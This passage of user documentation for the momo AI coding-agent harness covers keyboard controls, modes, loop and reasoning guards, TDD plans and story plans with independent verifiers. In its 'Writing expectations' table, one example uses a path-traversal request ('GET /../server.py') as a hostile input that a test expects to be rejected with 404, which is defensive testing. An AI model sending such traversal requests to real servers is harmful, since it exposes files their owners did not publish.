  - **↑/↓** — move the cursor between lines in multi-line input; at the top or bottom edge, navigates command history.
  - **Shift+↑ / Shift+↓** — navigate command history regardless of cursor position.
  - **Ctrl+Left / Ctrl+Right** — move cursor one word left or right (requires xterm-compatible terminal; also available as **Option+b / Option+f** on macOS with "+Esc" Option key).
  - **Ctrl+A / Home** — move cursor to start of the current line.
  - **Ctrl+E / End** — move cursor to end of the current line.
  - **Ctrl+K** — delete from cursor to end of the current line (kills the newline itself when the cursor is right before one).
  - **Ctrl+U** — delete from start of the current line to the cursor.
  - **@ path autocomplete**: typing `@` followed by part of a file name opens a fuzzy workspace search above the input (folders included), the same completion the web UI uses (`harness/complete.py`). With a `/` in the query (`@harness/llm/`) it lists that folder. `↑`/`↓` select, `Tab` inserts the first (or highlighted) entry, `Enter` inserts a highlighted one (with nothing highlighted it still submits), and `Esc` closes the list until you type again. A picked file replaces `@query` with `` `path/to/file` ``; a picked folder becomes `@folder/` and the list shows its contents. While the list is open, `Tab` inserts instead of switching focus.
  - **/ command autocomplete**: typing `/` at the start of the input lists the matching slash commands with their usage and description. It uses the same keys as `@`, and goes on word by word: a picked command or subcommand that takes more gets a trailing space and the list shows what can follow (`/plan ` → `stories ` → `approve ` → `once`), with live values for placeholders and folder-by-folder paths for path arguments (see the web UI section above).
  - When the model is waiting for input (after `ask_user`), the prefix changes from `›` to `?`.
- **Chat pane scrolling** — `↑`/`↓`, `PgUp`/`PgDn`. When a table or other wide content is present, `←`/`→` scrolls horizontally (chat focus required). While you are scrolled up, new output does not pull the view down; the status line shows `▼ NEW (PgDn)` until you are back at the bottom. Resizing the terminal re-wraps the transcript to the new width.
- **Changes** — `/changes` opens the [file checkpoints](#undoing-file-changes) over the chat pane, newest first, each with its files: `↑`/`↓` move, `Enter` shows the highlighted file's diff (`↑`/`↓`/`PgUp`/`PgDn` scroll it, `Esc` goes back), `Tab` switches between *by turn* and *since keep*, `u` undoes back to before the highlighted checkpoint, `r` reverts the highlighted file, `k` keeps everything, `Esc` closes. Actions close the overlay and ask `[y/N]` in the chat. The status bar shows `UNDO: n` while there are checkpoints.
- **Tool picker** — `/tools` opens a checklist of the current mode's tools over the chat pane: `↑`/`↓` move, `Space`/`Enter` turn the highlighted tool on or off, `?` prints its full description and parameters, `Esc` closes. The highlighted tool's description is shown under the list. The status bar shows `TOOLS: N off` while tools are off in this mode, and `TOOLS: N on demand (M loaded)` while [tools load on demand](#loading-tools-on-demand). See [Turning tools on and off](#turning-tools-on-and-off).
- **System prompt** — `/system-prompt` opens the composed system prompt in `$PAGER` (`less -R` if unset); `q` returns to momo. See [Seeing the system prompt](#seeing-the-system-prompt).
- **Focus** — Press `Tab` to toggle focus between Chat and Input. The active pane border highlights green.
- **Tool call visibility** — `/tool-output on|off` switches between full tool output and abbreviated mode (first 50 chars + `…`). Argument values are cut to 60 characters either way, as in the web UI; a written file's content shows in the diff.
- **Thinking output** — `[thinking]` blocks show the model's internal reasoning in orange/yellow. Toggle display with `/think-output on|off` or `Shift+T` (when chat focused). Hiding it doesn't change what the model sees; that is [`/think-history`](#sending-reasoning-back).
- **Markdown rendering** — assistant responses are rendered as formatted markdown by default. Headings use box-drawing decorations, lists use `•`/numbered prefixes, code blocks are prefixed with `│`, tables render with full box-drawing characters. Toggle with `/markdown on|off` or `Shift+M` (when chat focused). When a table is wider than the terminal, a horizontal scrollbar appears at the bottom of the chat pane; scroll it with `←`/`→` while the chat pane is focused.
- **Edit diffs** — whenever the model changes a file (`edit_file`, `append_to_file`, `write_file`, `delete_file`, `move_file`), the chat pane shows a colored diff of exactly what changed on disk instead of a terse `OK` line. Added lines are green, removed lines red, hunk headers cyan. Each line has a two-column line-number gutter (old | new): context lines show both numbers, removed lines only the old, added lines only the new — so every change is anchored to its position in the file. `write_file` to a new path shows as a new file, `delete_file` shows every line removed, and `move_file` shows a rename notice. Shown by default; toggle with `/diff on|off` or `Shift+D` (when chat focused). Choose the presentation with `/diff-style compact` (default — a `± path (+N -M)` header with hunks) or `/diff-style git` (full `git diff` layout with `diff --git`/`---`/`+++` headers). Diffs are display-only and reconstructed from disk at edit time, so a reloaded session shows the plain tool result rather than the diff.

## Modes

Press `Shift+Tab` to cycle through modes: **design → chat → plan → coding → momo → design**.

### Design mode (default)

The assistant acts as a design partner. It explores your codebase to understand existing code, asks informed questions grounded in what it finds, and builds a spec. It writes the design document autonomously once it has gathered enough information — no explicit trigger required. It will **not** create or modify code files.

Available tools: `list_directory`, `file_info`, `find_files`, `read_file`, `grep_file`, `grep_files`, `write_file`, `ask_user`, `scratch_write`

### Coding mode

The assistant acts as an engineer. It uses the full tool suite to implement changes: reading files, making targeted edits, running commands, and working with git.

Available tools: all design tools + `edit_file`, `edit_files`, `replace_symbol`, `delete_file`, `move_file`, `append_to_file`, `run_command`, and the code-navigation tools (`code_outline`, `find_symbol`, `read_symbol`, `find_references`)

#### Finishing the turn

In coding, momo and chat mode a reply without a tool call ends the turn. A reply that only announces its next step ("My next step is to implement…", "I will begin with the first task", a plan list ending "3. Run the tests") gets a note to take that step now instead, at most twice per turn, and the chat shows a system line saying why the turn went on. A question to you, an offer ("let me know…", "if you'd like, I'll also add a test"), something for later ("next time, let's…"), or a summary in the past tense ("Updated …, added …") ends the turn as before. In chat mode an announced lookup ("Let me read config.py.") gets the same note, while a question to you still ends the turn. It doesn't run in plan mode, while a plan or story runs (they end with their own tools), or in design mode. On a 26B, 10 of 12 failed multi-part runs had ended this way; with the note, none did (`evals/multipart_bench.py`).

A turn that hits its round limit (100, or 40 in design mode) ends with one more request without tools, asking the model what is done, what is left and the next step; that is the turn's reply. A reply cut off after a `write_file` in coding mode no longer ends the turn: only in design mode is the written file the end.

**Messages typed while a turn runs** are steered into it: before the model's next request, after the tool calls of its current step, as your own message. If the turn ended first, they run as the next turn. Esc drops them with a note.

**Server errors.** A transient error (429, 500, 502, 503, 504, a refused or dropped connection, a model still loading) is retried after 2, 4 and 8 seconds, with a system line before each try; Esc stops the wait. A prompt the server rejects as too long (llama.cpp's "exceeds the available context size" and the like) is compacted once and sent again. Other errors end the turn as before.

#### Loop guard

A small model can get stuck repeating itself: reading the same file again, re-running the same command, or sending edit after edit that fails the same way. In every mode, the harness watches each tool call and treats any of these as a loop:

- **The same call 3 times with nothing changed in between.** "Changed" means a write not made before, a context compaction, or an answer from you. Reading a file after each of three different edits is progress. Reading it three times in a row is not. The same write repeated 3 times also counts.
- **The same error 3 times from one tool,** even with different arguments, for example three different `edit_file` calls that all return "old_string not found". A successful call of that tool clears the count. A `run_command` that exits non-zero counts too, keyed on the last line of its output that names an error (`ValueError: …`, `FAILED …`, `error: …`), so three different probe scripts dying with the same exception are a loop. A non-zero exit that names no error (`grep` finding nothing) is not counted, and a command clears only the errors of commands like it (token overlap of 80% or more): a probe that runs fine says nothing about the test that failed. An exit code of 0 proves nothing when a pipe stage the harness doesn't strip may have replaced the command's own (`check.py | sed -n 40,60p` exits with sed's 0): such a run counts as failed if its output names an error and clears nothing if not, and neither does an exit 0 whose output names an error.
- **Edit churn: one definition edited while its check keeps failing.** An edit to a function followed by a failing command is one cycle; every new write counts as progress for the first rule, so edit, run, fail, edit again never repeats a call. After 3 cycles on one definition (named from the edit result's "inside function …") the model gets a warning, with the history kept and no reset counted: stop patching, write down the exact output the code should produce from the spec or a known example, and compare. A 4th cycle is a loop. A command like the failing one succeeding ends the churn.

When it sees a loop, the harness stops the tool loop and asks the model, with no tools and the loop still in view, to write an analysis. The analysis covers what it was trying to do, what it repeated, why that isn't working, what it knows now, and a different approach. The history is then cut back to just before the loop's first call, and the analysis takes its place, followed by a note not to repeat the call. The loop's messages are kept for `/export full`, marked *removed from context by loop reset*. Files changed during the loop stay changed. If the model gives no usable analysis, a short factual one from the harness takes its place.

After 2 resets in one turn (or one plan step), a third loop stops the turn with an error. In plan execution this pauses the plan as usual.

Both numbers are settings, saved like the others:

| Command | Flag | Default | Range |
|---|---|---|---|
| `/loop-guard [n\|off\|on]` | `--loop-guard N\|off` | `3` repeats | `2`–`20`, or `off` (`on` restores the last number) |
| `/loop-guard resets <n>` | `--loop-resets N` | `2` resets per turn | `0`–`10`; `0` stops the turn at the first loop, without a reset |

`/loop-guard` alone shows both. In the web UI, the `LOOP` badge in the status bar opens them; View → All settings… → Context has them too.

#### Reasoning watch

A reply can think for a long time before it acts. On a local model, 20k tokens of reasoning take minutes, and a model caught in a repetition loop writes the same lines until `/max-output-tokens` cuts it off. While a reply streams, the harness watches its reasoning and stops the reply when either of these happens:

- **Over budget**: the reasoning passes `/think-budget` tokens (default 8,000, counted at 4 characters a token).
- **Repeating**: one line of 40 or more characters comes back 3 times within the last 6,000 characters of reasoning, the same apart from case and spacing. Short lines ("Wait.") and step-by-step tracing with changing numbers don't count.
- **Compressing**: once 8,000 characters have streamed, the last 24,000 compress (zlib) to under a tenth of their size. That catches loops the line rule can't see: a short sentence repeated thousands of times, or a whole code block written out again and again. Looping text compresses to 0.5–9%; healthy reasoning and code stay above about 17%.

The reply text gets the compressing check too (`/think-budget reply-repeat`): a model can loop in what it writes as well as in its reasoning, and one test run streamed three such replies to the 25,000-token cap. A looping reply is dropped from the history entirely, so the next reply isn't primed to repeat it. Any reply the output cap cuts off without a tool call keeps only its first 1,500 characters in the history. When a cut-off call turns out to be a loop, the note tells the model to call the tool directly instead of splitting the call.

The harness then drops the reply (nothing in it runs) and asks the model, in a note marked as the harness's, to decide from what it already knows and act. For a long reply the note carries where its reasoning had got to; for a repeating one, the line it kept coming back to. The next request runs without thinking. The reasoning stays in the chat and the transcript, but isn't sent back. At most 2 replies in a row are stopped; a reply with a tool call in between re-arms the watch, so a long story or plan step stays watched. After 2 stops in a row with no progress, the next reply runs to the output cap as before. A non-streamed reply (`--no-stream`) isn't watched.

| Command | Flag | Default |
|---|---|---|
| `/think-budget [n\|off]` | `--think-budget N` (`0` = off) | `8000`; at least `1000` |
| `/think-budget repeat [on\|off]` | — | `on` |
| `/think-budget reply-repeat [on\|off]` | `--reply-repeat on\|off` | `on` |

#### Progress note

The 10-tool-only-turns nudge misses a model that writes one line with every call, as coding mode asks it to. A model that keeps reading without acting needs something else. So the harness also counts tool calls in a row that changed nothing: no file written, no question to you, and no plan or story tool called. At 15 such calls (12 in momo mode, 25 while investigating in plan mode or writing stories), the model gets a note asking it to act. A coder should make the change if it knows enough, otherwise get the one fact it still needs; a planner should call `create_plan` once it can name every step's file and function; a designer should ask its next question. A second note comes at twice the count, then none: the loop guard and the iteration cap stay the hard stops. `/progress-note off` (or `--progress-note off`) turns it off.

In the web UI, the reasoning watch is in the thinking menu (the `THINK` badge) and both settings are in View → All settings… → Context. The TUI status bar shows `THINK-CAP` and `PROGRESS` when they differ from the defaults.

#### Calls that were not run

Some calls never run, and each still gets a result that says why and what a retry should change:

| Case | What the model gets |
|---|---|
| The reply hit the output limit (`/max-output-tokens`) or the context window in the middle of a call, so its arguments are not complete JSON | `ERROR: not run — your reply hit the 25,000-token output limit before this write_file call was complete…`, with advice for the tool: write a file in parts (`write_file`, then `append_to_file`), make an edit smaller, or split the work |
| The arguments are not valid JSON, without a cut-off | `ERROR: not run — the arguments … were not valid JSON (…)` |
| You pressed Esc while an earlier call in the same batch ran | `ERROR: not run — the user interrupted the turn before this call ran` for each call left |
| A call written as text was cut off (`<tool_call>{"name": "write_file", …` with no end) | The text before the call is kept, and a note marked as the harness's gives the same advice. At most 2 such notes per turn |
| The reply was cut off with nothing to show and no reasoning (the server dropped an unfinished call) | The cut-off retry asks for a smaller call instead of "write a brief response" |

Before this, a cut-off call ran with no arguments: the model was told an argument was missing and sent the same oversized write again, and a tool with no required arguments ran on its defaults. Every result starts with `ERROR: not run`, so the same cut-off made 3 times is a [loop](#loop-guard). When the cut-off reply also had reasoning, the next request runs without thinking, since reasoning shares the output budget.

### Plan mode

Plan mode is for features and bugfixes you want thought through before any code changes. The assistant investigates the code and the options for the change, asks you about the decisions that shape the plan, and then writes a concrete implementation plan. Nothing is edited until you approve that plan. Approving switches momo to **coding mode**, and it carries the plan out step by step with coding mode's prompt, tools, tool choices and loaded skills, keeping track of which step it is on. When the plan is done you stay in coding mode, so your next message is a normal coding turn rather than a new plan; `/plan` takes you back.

Switch to it with `/plan` (or `Shift+Tab`) and describe the feature or bug.

#### 1. Investigate

The assistant explores the code (`find_files`, `grep_files`, `read_file`, `find_symbol`, `find_references`, …) and follows the code path the change touches. For a bug it tries to reproduce the problem with `run_command` (run the failing test, the script, or a one-liner), and it finds how the project is tested. `run_command` is available so it can observe the system, not so it can change it; `/run-confirm on` makes every command ask first.

It then works out the decisions that shape the plan: the approach, the scope, behaviour on edge cases and errors, compatibility with existing callers and data, and how the change is verified. For each it looks for 2–3 real options in the code (a helper or pattern to reuse, a library the project already has, the plausible places for the change), with the trade-off of each and the one it recommends.

#### 2. Ask before planning

Before it writes the plan, the assistant asks you about those decisions: usually 2–5 questions, fewer for a small fix and more for a large feature, highest-impact first and one at a time. Each one is an `ask_choice` with the options it found, its recommendation first and marked "(recommended)". It uses `ask_user` only for an open question with no options to offer. It doesn't ask what the code answers or what you already said, and it asks again only about decisions your answers or later feedback open.

A first `create_plan` made before any question is sent back once with a note to ask first. A question the model writes in its reply counts once you answer it in your next message. Sent again, it goes through, since a small, fully specified fix may need no question; the plan's goal then says so. `/plan questions off` (or `--plan-questions off`, or View → All settings… → Context in the web UI) turns this check off. It never applies to revising a plan already shown.

#### 3. Plan

The assistant calls `create_plan` with a title, a goal (the root cause, the options considered, the decisions and your choices), and an ordered list of steps. Each step names the file and function it changes, what the change is, and how to verify it. The last step runs the project's tests.

The harness writes the plan to **`.momo/plan.md`** in the working directory and shows it in chat:

```markdown
# Plan: Fix paginate() dropping the last partial page

## Goal

paginate() stops its range before the final partial page; page_count() floors instead of rounding up.

## Steps

- [ ] 1. **Fix paginate() loop bound**
  In pager.py paginate(), iterate while start < len(items) so the trailing partial page is kept.
  Files: pager.py
- [ ] 2. **Use ceiling division in page_count()**
  In pager.py page_count(), return (n_items + page_size - 1) // page_size.
  Files: pager.py
- [ ] 3. **Add regression tests and run the suite**
  Add partial-page cases to test_pager.py, then run python -m unittest -v.
  Files: test_pager.py
```

#### 4. Confirm

The harness then asks: *Execute this plan?*

| Answer | Effect |
|---|---|
| `y` | Approve and start executing immediately |
| `n` (or empty) | Keep the plan for later. The status bar shows `plan [awaiting approval]`. Start it with `/plan run` |
| anything else | Treated as feedback. The assistant investigates further if needed and submits a revised plan |

You can also **edit `.momo/plan.md` by hand** before answering (or before `/plan run`). You can reword, reorder, add, or delete steps, or mark a step `[-]` to skip it. The file is re-read when you approve, so your edits are what gets executed.

#### 5. Execute

The harness drives the plan one step at a time:

- Before each step, the plan with its progress is rendered into the system prompt, with `▶` marking the current step. The model always knows where it is, even after context compaction.
- Each step arrives as a `Plan step i/N` message and runs the full coding loop. The prompt is the coding agent's prompt, the tools are the full coding tool set, and each step gets its own 100-iteration budget, with the same retries and nudges.
- The model ends a step by calling `complete_step(summary)`, or by replying with text only. Tool calls after `complete_step` in the same turn are not run, so the model can't wander into the next step.
- If the model discovers the rest of the plan is wrong, it calls `revise_plan` with the corrected remaining steps. Finished steps are kept. Any step left out of the revision is reported in chat, and the model is told, so nothing gets dropped silently.
- Progress is visible in the status bar (`MODE: plan [exec 3/7]`) and in `.momo/plan.md`, where the checkboxes update as steps start (`[~]`) and finish (`[x]`, with a short note).

When the last step is done, the harness reports *Plan complete* and **deletes `.momo/plan.md`**.

#### Pausing and resuming

If a step is interrupted (Esc or `Shift+C`), hits a backend error, or runs out of iterations, execution **pauses** at that step. The plan and its progress stay in `.momo/plan.md` and in the saved session. To continue:

- `/plan resume` picks up at the paused step, or
- type any message: it is passed to the model as extra context for the resumed step (e.g. *"the test runner is `make test`"*).

This also works after restarting the harness and reloading the session with `/session`. `/plan cancel` discards the plan and deletes the file.

#### Test-driven (TDD) plans

`/plan tdd` switches to plan mode with a test-driven plan, and `/plan normal` switches back. The type is saved with the session. The status bar shows `plan (tdd)`, and the web UI has a **normal plan / TDD plan** selector next to the mode picker while in plan mode.

A TDD plan states what each step and the whole change must achieve, and the tests are written before any code:

- `create_plan` also takes a `test_command` (the whole suite, exiting non-zero on failure), `tests` on every step (its expected outcomes, e.g. `add(2, 3) → 5`) and `acceptance` (the outcomes of the whole change). In `.momo/plan.md` these show as `## Test command` and `Expect:` lines, with a `Tag:` per step.
- The harness wraps the steps in two stages of its own. First, **write the tests**: complete tests for every step and for acceptance are written, each **skipped** with the framework's own marker on its own line above the test and the step's tag in the skip reason, e.g. `@unittest.skip("tdd-step-2")`, `@Disabled("tdd-step-2")`, `#[ignore = "tdd-step-2"]`, `it.skip("… (tdd-step-2)")`. Last, **acceptance**: the `tdd-acceptance` tests are switched on.
- When a step starts, the **harness switches its tests on**: it deletes the marker lines carrying the step's tag, then runs `test_command` once and puts the result in the step's instructions. The model starts from the failures it has to fix. If the tests already pass before any code change, the model is told they don't check the step and must be made to fail first. A tagged line that is more than a plain marker (such as `it.skip("… (tdd-step-2)", () => {`) is left for the model to change.
- Every stage ends at a **gate the harness checks itself** when the model calls `complete_step`:
  - writing the tests: every tag must appear in the project, and no test may be only its skip marker (a test with an empty body checks nothing);
  - a step: its tag and earlier steps' tags must be gone;
  - acceptance: no tag may be left.

  After that the harness runs `test_command`, which must exit 0, so the model doesn't need to run the suite itself first. If the gate fails, `complete_step` is refused with the reason and the test output, and the model keeps fixing. A step that ends with a text reply is gated too. After two more failed attempts the plan pauses.
- **Test changes are audited.** The harness records which test belongs to which step when the tests are written, and compares the test files at each step's gate with how they were when the step started:
  - a deleted check (an `assert…`/`expect…` line) is refused;
  - so is any change to a test of a step that is already finished;
  - any other change, such as a corrected expectation, is listed in the chat as *Test lines changed in step N*.
- **Three refusals in a row ask you.** After the third failed gate on the same step, momo asks for guidance for the model, or `pause` to stop the plan there (resume with `/plan resume`).
- The harness's own edits (switching tests on) show as diffs, like any other file change.
- **Slow suites.** A plan can also give a `step_test_command` with `{files}` (the stage's test file paths), `{dirs}` (their directories, as `./dir`) or `{stems}` (their names), e.g. `python -m pytest -q {files}` or `go test {dirs}`. The harness fills it from the stage's real test files and uses it for the red check, and the step instructions offer it to the model. The full `test_command` stays the gate. The template is tried once when the tests are written; one that fails while everything is still skipped is dropped, with a note.
- **One full run, not two.** When the model's own last command was exactly `test_command` (verbosity flags such as `-v` aside, and no pipe other than a trailing `| tail`, which `run_command` takes off), it passed, and nothing was written since, the gate uses that run instead of running the suite again. Its result says *your run of … just before*.
- **Steps with nothing to do are dropped.** A planner step that touches no production file and only runs or keeps the tests green ("Run the full test suite", "Keep existing tests green"), or is its own "Acceptance" step, duplicates what the TDD plan does at every gate and in its acceptance stage. It is dropped with a note. A plan made only of such steps is refused. When a real step's tests already pass right after they are switched on, the model is told to call `complete_step` and say so if nothing needs changing.
- `evals/tdd_bench.py` measures all of this against a live model (see `evals/README.md`).

Tests for later steps stay skipped, so they never break the build. They count from the moment their step is implemented. Approving a TDD plan also approves running its `test_command` after every step, without a `run_command` confirmation.

#### Story plans

`/plan stories` plans in two layers, for work a small model would get lost in as one step (the tiny-mud runs spent 60–90 calls on "Implement the WebSocket module"):

1. **Interfaces, phases and requirements.** The planner investigates as usual, then declares the product's `interfaces` (how it is used: "CLI: `python3 tool.py <file>`", "Service: `python3 server.py`, HTTP on localhost:8000", "Library: `import pager`", output files). Each step of its plan is a *phase*: a vertical slice the user can already exercise through those interfaces, with an `outcome` and `acceptance`, the expected behaviour that closes it (see [Writing expectations](#writing-expectations)). It also splits your request into `requirements`, one line per thing you named (each command, endpoint or message), each assigned to the phase that delivers it; they are kept on the plan as `## Requirements`. A list in the request of what the product offers (`Commands: look, go/n/s/e/w, say, …`, or endpoints, features, functions, options) must have every item named by a requirement, and phase 1 must have an example that acts through an interface, so it is a thin end-to-end slice rather than an engine on its own. The planner writes the plan the way stories are written: `create_plan` with the frame and an outline (one `{title, outcome}` line per phase), then `write_phase` for each phase, one per turn, then `finish_plan`, which shows the plan for approval. A refused call lists every problem at once with a valid phase to copy. The planner fixes it in the same context; a second refusal in a row **clears the context**, and the planner starts again from a summary the harness writes from its own records — your request, the questions you answered, the planner's findings, its draft with each phase marked kept or refused, every reason, and the next call to make. Accepted phases stay in the draft, matched to a re-sent outline by title (so reordered phases keep their own text). A `create_plan` with no steps only changes the frame, and a refused one changes nothing: the outline and the phases written stay. A `write_phase` without its number is taken as the phase its title names, else the next one not written; refused, such a fragment is answered in place and never restarts the planner. A phase must fit one `write_phase` call (about 6 expectations); one cut off at the output cap is told to shrink it or split it into more phases in the outline. A plan or story call whose arguments ran into chat-template tokens (`<tool_call|>`) is refused before anything is stored. After 5 restarts planning pauses, with the summary in `.momo/plan-draft.md`; your next message continues from it. A requirement that the tests exist or pass ("Unit tests for the parser pass") is the harness's business: it is proven at the last gate by the request's test command, or, when the request names none, the one it implies (`python3 -m pytest`, `python3 -m unittest discover -s tests` for Python, `npm test`), so it needs no expected behaviour; an expectation that only runs the tests (the test command, or a test file in what is done or in what must come out), or that has no examples and only says the tests pass, is dropped from a phase, with a note. You approve the plan as usual. The plan file keeps your request and goal as written, headings included.
2. **Stories, written when a phase starts.** A *story writer* (its own role: read-only tools, `run_command`, no `ask_user`) looks at the code **as it is then**, plus each earlier phase's report and what its stories delivered, and breaks the phase into at most 12 stories in three steps: an outline with `plan_stories` (id, title, dependencies, one line of what each provides), then **one story per turn** with `write_story`, then `finish_stories`. Writing them one at a time keeps a small model from working out the whole set in one long chain of thought; while it writes, it may rewrite an earlier story (same id) or change the outline. A story is about one function or class with its unit tests, and has a description, technical details, hints, pitfalls, the interfaces it `provides` to later stories, `depends_on`, and acceptance criteria: expected behaviour with examples, never check commands or code. The harness validates the set and sends problems back to the writer: the outline and each story as they arrive, the whole set at `finish_stories`. It checks:
   - ids;
   - missing or cyclic dependencies, and dependencies on stories not delivered;
   - every criterion has at least one example with what is done and what must come out (an example without an exact value — a `quoted` text, a code, a count — is stored with a note), and no code (an `import` statement, `assert`, dunder names, `object.method(` — a declared library's own `module.func(` calls are fine);
   - duplicate stories (the same title, or the same files and examples);
   - requirements: each requirement of the phase (and any earlier one not proven yet) needs an expected behaviour that names it in `covers`. One criterion may cover at most 3 requirements. A requirement about the test suite is not due: the last gate's test command proves it.

   A story sent without a title or dependencies keeps the ones from its outline line. The writer sees the user's original request (kept on the plan as `## Request`), the interfaces, and the requirements its phase must cover.
3. **Approval.** By default you approve each phase's stories before they run: answer `y`, edit the file first, or give feedback that goes back to the writer. The feedback is repeated on every tool result of that pass until `finish_stories`. `/plan stories approve auto` (or its old name `once`) runs them without asking; the web UI has it, and the turn cap, under Settings → Context. A proposed change to *later* phases (`phase_revision`) is checked like a written phase, asked after you approve the stories, and applied only then; it moves the requirements it names, and any requirement left past the new last phase moves to that phase.
4. **One story at a time, each in a fresh context, then an independent verifier.** The harness runs the next story whose dependencies are done. The model sees the coding prompt, the story, the interfaces, and for each dependency what it provides and delivered plus the current outline of the files it changed — not the earlier conversation, which goes to the archive (`/export full` shows it, marked *story*). It builds the story and its unit tests (any test file it adds is run too) and calls `complete_story`, which submits it to a **verifier**: a separate role in a fresh context that reads the code, writes a small black-box test per expectation in `tests/acceptance/` (shell, Python, a socket script — whatever fits the product), runs it, saves it with `save_acceptance_test` and gives a verdict per expectation with `finish_verification`. It may write only in `tests/acceptance/`, and its tests drive the product from outside: a test that imports the project's own modules is refused (unless the interfaces declare a library), since a test of internals breaks when the code is reorganised although the product still behaves. Files it wrote but did not save are removed. The harness holds the verifier to account: a saved test must contain every expected value of its examples, the harness runs it itself, and a `pass` needs a saved test that passed. A verifier pass gets 8 turns plus 5 per expectation (at most 40). An unmet expectation goes back to the implementer as a report with the test to run, in its own context. One the verifier finds `unclear` (it cannot be checked as written) says nothing against the work: the story is accepted and the expectation is verified again at the phase gate, where the writer can restate it. One that acts through an interface not built yet (the engine story before the server story) is `not_yet`: it is deferred to the phase gate, where the path is complete. When none of the files the interfaces run exists yet (`python3 server.py` → `server.py`), the story's expectations are deferred without a verifier pass. So is one the verifier did not get to in its pass and then in a pass of its own: a verifier that ran out of turns says nothing about the expectation. Story roles leave no process behind: a foreground `run_command` that left something running (`python3 server.py & …`) has it stopped, with a note, so the next test finds its port free. A story that created scratch-looking files outside its own (`verify_*.py`, `*.pid`, `*.log`) is asked once to delete them. On success the harness records the summary, the files and definitions changed, and the acceptance tests. A reply without a tool call gets a note, up to 3 times per story; a story that ends in text is verified the same way. Background commands a story, writer or verifier started are stopped when it ends, and a test command's leftover processes go with it. Once a story has used two thirds of its turns, it is told how many are left. A story that reaches its turn limit is not failed outright: its tests and the verifier run as for one that ended in text, and it is accepted when they pass. When your request names a test command (`python -m unittest` must pass), the story's brief says how tests must look for it to find them, `complete_story` refuses while that command finds no tests, and a test failing with `No module named '<a project module>'` gets a hint on how to run the tests.
5. **Failure.** A story fails when the verifier reports unmet expectations 3 times, it runs out of turns (`/plan stories cap N`, default 40) with expectations its verifier does not find met, or the [loop guard](#loop-guard) stops it. The writer then re-splits it, replacing it and its pending dependents with new stories using the failure. A re-split (or a fix pass) adds to the phase's stories as they were when the pass started, so drafts sent back with feedback never count as existing stories, and a draft you sent back that was never approved resumes as that same pass on `/plan resume`, with the phase's finished stories kept. The writer can retire other pending stories with `plan_stories`' `replaces` (duplicates, or work the new stories cover). A replacement that fails too pauses the plan: edit the story in its file (mark it `[ ]` to retry) and `/plan resume`. A re-split's brief lists the files the failed story changed, since its edits stay in the code.
   **A bug in earlier code** is not a failure: the story fixes a small one itself, or calls `report_defect` (the file, the problem, the failing output). The story then goes back to pending without counting as an attempt, the writer adds one fix story with a regression test, and the story waits for it and runs again (a fix story that depends on the blocked story is refused as a cycle). A second `report_defect` from the same story counts as a failure. **A wrong expectation** (it asks for something the story is not about, or no product could meet it) is reported with `report_defect`'s `criterion`; the writer replaces the story with one doing the same work under corrected expectations, and its dependents wait for the replacement.
6. **Phase gate and report.** When all stories are done, a verifier pass checks the phase's own expectations and the stories' deferred ones, and saves their tests (here `not_yet` fails the gate); then **every acceptance test saved so far is run again**, so a later story cannot silently break what an earlier one delivered. The last phase's gate also runs any command your request says must pass, exactly as written (e.g. "`python -m unittest` must pass"; one that runs no tests fails), and fails while a requirement has no passing acceptance test. At the gate the verifier takes the expectations 4 at a time (`GATE_BATCH`), each batch in its own pass, and one a shared pass did not get to gets a pass alone; what is still unverified is reported apart from failures. A gate that fails only because the verifier ran out of turns is verified once more with more turns, then pauses; no fix pass is written for it, since new stories cannot help. Every saved test that fails is listed with its id (`P1.S1.4`: story S1 of phase 1, expectation 4). When one checks behaviour the phase replaced on purpose (a placeholder reply), the fix pass retires it with `finish_stories`' `retire` instead of bringing it back: it is shown with the stories for approval, marked `Retired` in the story file, no longer run, and no longer counts as proof of a requirement. An expectation the gate's verifier finds `unclear` is restated in a new story and the unclear one retired the same way. When retiring is all the fix needs, `finish_stories` takes `retire` with no new stories. A failing gate gets one pass of fix stories, then the plan pauses; a message you send then goes to the next story writer or story (they start from a fresh context). When it passes, a short no-tools call writes the phase report (what exists, interfaces, deviations, gaps) that the next phase's writer starts from. The report works from what was proven: verified expectations, checks passed and test names, with `provides` marked as only planned. The harness adds its own `## Requirements` table, with each requirement ✓ and the acceptance test that proves it, or ✗. It is shown in the chat and kept at the end of `phase-N.md` under `## Report`.

##### Writing expectations

An acceptance criterion says what the user observes, never how the code does it. It is a behaviour in plain words plus at least one example: what is done through an interface → what must come out, with the exact values.

| Product | Good | Not like this |
|---|---|---|
| CLI | given "`python3 csv2json.py data.csv --pretty`" → "exit 0, a JSON list of `3` objects, the first with `\"name\": \"Ann\"`" | "`convert()` returns a list" |
| Service | given "Ann in the Great Hall sends `look`" → "the reply names `Great Hall` and the exits `north`, `east`"; given "`GET /../server.py`" → "status `404`" | "`Room.__init__` sets exits" |
| Library | given "`paginate(range(11), 5)`" → "`[[0, 1, 2, 3, 4], [5, 6, 7, 8, 9], [10]]`" | "assert len(pages) == 3" |
| Output files | given "`python3 build.py`" → "`build/index.html` contains `<title>Home</title>`" | "build() writes files" |
| Several actors | given "Ann and Bob in the Hall; Ann sends `say hi`" → "Bob's next poll contains `Ann says: hi`" | "say() appends to the queue" |

The tests are written afterwards, against the code as it turned out, so no file or class name in a criterion can mismatch it. Untrusted input (paths, names, typed commands) gets an example of the hostile case. An example without an exact value is accepted with a note: the verifier's test is then held to nothing. Older plans' `check` commands are no longer run (their `Check:` lines are dropped).

Stories live in `.momo/stories/<plan-name>-<YYYYMMDD-HHMM>/phase-N.md`, one folder per plan so a new plan never reads an old one's stories. You can edit them before approving or while the plan is paused; delivered stories keep what the harness recorded. The folder is kept when the plan completes, with a copy of the final plan. The status bar shows `phase 2/5 · S3 (2/6) · turn 7/30`.

In the web UI, the plan drawer (the status-bar chip or the plan button) shows every plan as a **timeline**: a rail with a node per step, solid up to the step being worked on (marked with a steady accent bar) and dashed after it. A stories plan's phases have their stories on a branch, in run order, each with its status, `← S2` dependencies, turn, attempt, refusals, verifier verdicts (`✓2 ✗1`) and time; a TDD step's branch lists its expected outcomes. Every node folds; its details are foldable sections (a story: acceptance with ✓/✗ and the failing output, description, technical details, hints · pitfalls · provides, delivered; a step: details, outcome, the phase gate's result, report). *Follow* keeps the current node in view until you scroll; *Expand all* / *Collapse all*; *⤢ Wide* turns the drawer into a wide view with the selected node's details in a pane beside the rail (Esc goes back). Hovering a story highlights what it needs (green) and what waits on it (amber). `↧` jumps to where a story's run starts in the transcript, and clicking a `▶ P1.S3 — …` or `▶ Plan step 2/5: …` line there opens that node. *Plan file* shows the plan's markdown instead. The drawer refreshes while the plan runs.

#### Plan commands

| Command | Description |
|---|---|
